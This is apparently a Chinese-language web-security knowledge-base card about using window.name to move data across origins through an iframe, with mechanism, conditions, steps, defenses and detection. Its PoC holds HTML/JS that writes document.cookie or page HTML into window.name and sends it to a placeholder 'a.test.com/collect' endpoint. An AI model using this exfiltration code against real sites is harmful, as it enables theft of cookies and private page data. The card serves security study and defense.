---
id: web-generic-window-name-cross-origin-data-transfer
title: window.name 跨域数据传递：受控页把数据写入 window.name，同一 iframe 导航到同源页后读取，绕过同源策略把数据带回攻击者域
type: scenario
domain: web
path: web/generic
technique: window-name-cross-origin-data-transfer
tags:
- web
- window-name
- cross-origin
- same-origin-policy
- iframe
- data-exfiltration
- browser
- frontend
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1538
  verified_at: '2026-12-22T16:04:44+08:00'
  notes: 已对照原文核对：机制、触发条件与利用步骤同原文第 3 节 iframe.name 跨域传递数据的文字描述一致；原文代码位于未下载截图中，PoC 已注明按文字原理还原；dedup 与相邻卡边界成立；未执行 PoC
url: /docs/web/generic/web-generic-window-name-cross-origin-data-transfer/
draft: false
kb_aliases:
- window.name 跨域传递
- window.name 跨域读取
- window.name 数据中转
- iframe.name 跨域传数据
- window.name 通道
- 跨域数据回传 window.name
- window.name transport
---

## 一句话结论

`window.name` 挂在浏览上下文（Window 对象）上而不是文档上，同一 iframe 跨源导航后值仍然保留，且加载完成后的同源页面可以直接读取；当攻击者能控制目标源 B 上的页面内容时，让 B 页把数据写进 `window.name`，再把同一个 iframe 导航到攻击者源 A 的页面，A 的脚本即可读出数据——全程不跨源访问属性，同源策略无从拦截，数据因此从 B 源回到 A 源。

## 原理

- 同源策略阻止 A 源脚本读取 B 源 iframe 的 `contentDocument` 和大多数 `contentWindow` 属性（跨域时连 `contentWindow.name` 也读不到），但 `window.name` 是浏览上下文的字符串属性，随窗口/iframe 对象在多次导航之间保留，不随文档更换而清空。
- 任何文档都可以给**自己所在窗口**的 `window.name` 赋值；导航到新文档后，新文档读到的是同一个 Window 对象上的 `name`。因此数据页（B 源、内容可控）执行 `window.name = data` 之后，只要这个 iframe 再加载一个与攻击者同源的页面，该页面的脚本与当前文档同源，就能合法读取 `iframe.contentWindow.name`。
- 跨域 iframe 的 `location` 可写（只是不能读），所以 A 页可以在第一次 `onload` 后把 iframe 的 `location` 指向 A 源的空页面，等第二次 `onload`（A 同源页加载完成）再读 `name`。原文测试中 `a.test.com` 与 `b.test.com` 未设 `document.domain` 仍算跨源，该通道照样成立，不依赖同父域。
- 为什么能拿到数据：写入 `window.name` 发生在 B 源（数据属于 B 源页面自己），读取发生在 A 源页面读取自己窗口上的属性，两步都没有跨源属性访问，同源策略不参与。
- 边界：目标页若返回 `X-Frame-Options: DENY/SAMEORIGIN` 或 `CSP frame-ancestors` 拒绝被嵌入，iframe 方案不可用；2021 年前后起主流浏览器为反跨站跟踪陆续在跨站导航时重置 `window.name`（行为与版本相关，需按目标浏览器实测）；数据须编码成字符串写入 `window.name`，过大时需分片多次传输（原文未讨论）。
- 原文措辞：原文把该法称为「通过 iframe.name 跨域传递数据」，原理描述为「先 iframe 加载数据页面，此时 window.name 传递给了 iframe 的 name，再利用跳转到同源的页面下，输出数据」；其可复现的核心即本卡所述的 window.name 跨导航保留 + 同源页读取。

## 触发条件

- 攻击者能控制目标源 B 上的页面内容（如上传 HTML、存储型 HTML 注入、用户可编辑的 HTML 页面等），使其能在 B 源执行脚本并写入 `window.name`；
- 该 B 页面允许被攻击者页面 iframe 嵌入（无 `X-Frame-Options` / `CSP frame-ancestors` 限制）；
- 攻击者页面 A 能把该 iframe 导航到 A 同源页面（跨域 iframe 的 `location` 可写），并在加载完成后读取 `contentWindow.name`；
- 浏览器在跨站导航后保留 `window.name`（原文测试环境如此；现代浏览器可能重置，需实测）。

## 利用步骤

1. 确认 B 源存在攻击者可控的页面内容且该页可被嵌入；在 A 页用 `<iframe src="http://b.test.com/data.html">` 加载它。
2. B 页（可控内容）把要带出的数据编码后写入 `window.name`，例如 `window.name = document.body.innerText` 或 `window.name = document.cookie`。
3. A 页在 iframe 第一次 `onload` 时，把该 iframe 导航到 A 源页面：`f.contentWindow.location = 'http://a.test.com/blank.html'`（跨域只能写 `location`，不能读）。
4. iframe 第二次 `onload`（A 同源页加载完成）时，A 页读取 `f.contentWindow.name`，拿到 B 源数据并外带。
5. 数据量大时由 B 页按批次改写 `window.name` 并重复导航/读取。

## PoC

攻击者页面（A 源）：

```html
<!-- http://a.test.com/getB_byname.html -->
<iframe id="f" src="http://b.test.com/data.html"></iframe>
<script>
  var f = document.getElementById('f');
  var stage = 0;
  f.onload = function () {
    stage++;
    if (stage === 1) {
      // B 页已把数据写入 window.name；跨域 iframe 的 location 可写
      f.contentWindow.location = 'http://a.test.com/blank.html';
    } else if (stage === 2) {
      // 当前 iframe 已是 A 同源页，可读取 window.name
      new Image().src = 'http://a.test.com/collect?d=' + encodeURIComponent(f.contentWindow.name);
    }
  };
</script>
```

B 源受控页面（数据页）：

```html
<!-- http://b.test.com/data.html -->
<script>
  // 把 B 源数据写入当前浏览上下文的 window.name
  window.name = document.documentElement.innerHTML;  // 或 document.cookie / 同源接口返回的数据
</script>
```

A 源 `blank.html` 只需返回任意 200 的 HTML。

说明：仅用于授权测试；示例域名均为占位。原文的完整代码在截图中（kb next 未下载到本地），本 PoC 按原文文字描述的原理还原。

## 变体与关联

- 同篇的另一种跨源回传通道：iframe + location.hash 中转 [[web-generic-iframe-location-hash-cross-origin-data-relay]]
- 同父域子站把 document.domain 放宽到公共父域后互读 [[web-generic-xss-document-domain-relaxation-subdomain-xss-escalation]]
- 借 `<base target>` 把 CSRF token 吞入并成为攻击者页 `window.name` 的悬挂标记链 [[web-generic-xss-csp-dangling-markup-base-target-window-name-csrf]]
- window.name 作为客户端 CSRF 的攻击者输入源（方向相反：攻击者写入、目标页读取）[[web-generic-csrf-client-side-js-input-forge-request]]
- 跨域 iframe 的 name 成为全局命名属性的另一种用法 [[web-generic-xss-cross-origin-iframe-name-global-variable-hijack]]
- 其他跨源数据读取面：JSONP 劫持 [[web-generic-jsonp-hijack-script-credential-read-token-theft]]、XSSI [[web-generic-xssi-dynamic-js-sensitive-data-prototype-hook]]、CORS 通配 [[web-generic-cors-wildcard-star-anonymous-read]]
- 变体：把「导航 iframe 到同源页」换成让 B 页自己 `location = 'http://a.test.com/#' + data` 或 `postMessage`，可省去同源页读取步骤，但前提变为 B 页愿意跳转/发送。

## 检测与防御

- 防御：敏感页面禁止被 iframe 嵌入（`X-Frame-Options: DENY` 或 `CSP frame-ancestors 'none'`）；不要把敏感数据写入 `window.name`；用户可控 HTML 放到独立源（sandbox 域）而不是主站源；启用现代浏览器在跨站导航时重置 `window.name` 的隐私缓解。
- 检测：页面脚本出现把敏感数据赋给 `window.name` 的代码；iframe 在短时间内被二次导航到外部源；跨源 iframe 导航与随后的异常外带请求。
- 修复思路：根因是「可控内容与敏感数据同源」，应从上传/HTML 注入入口收敛，而不是只靠浏览器行为。
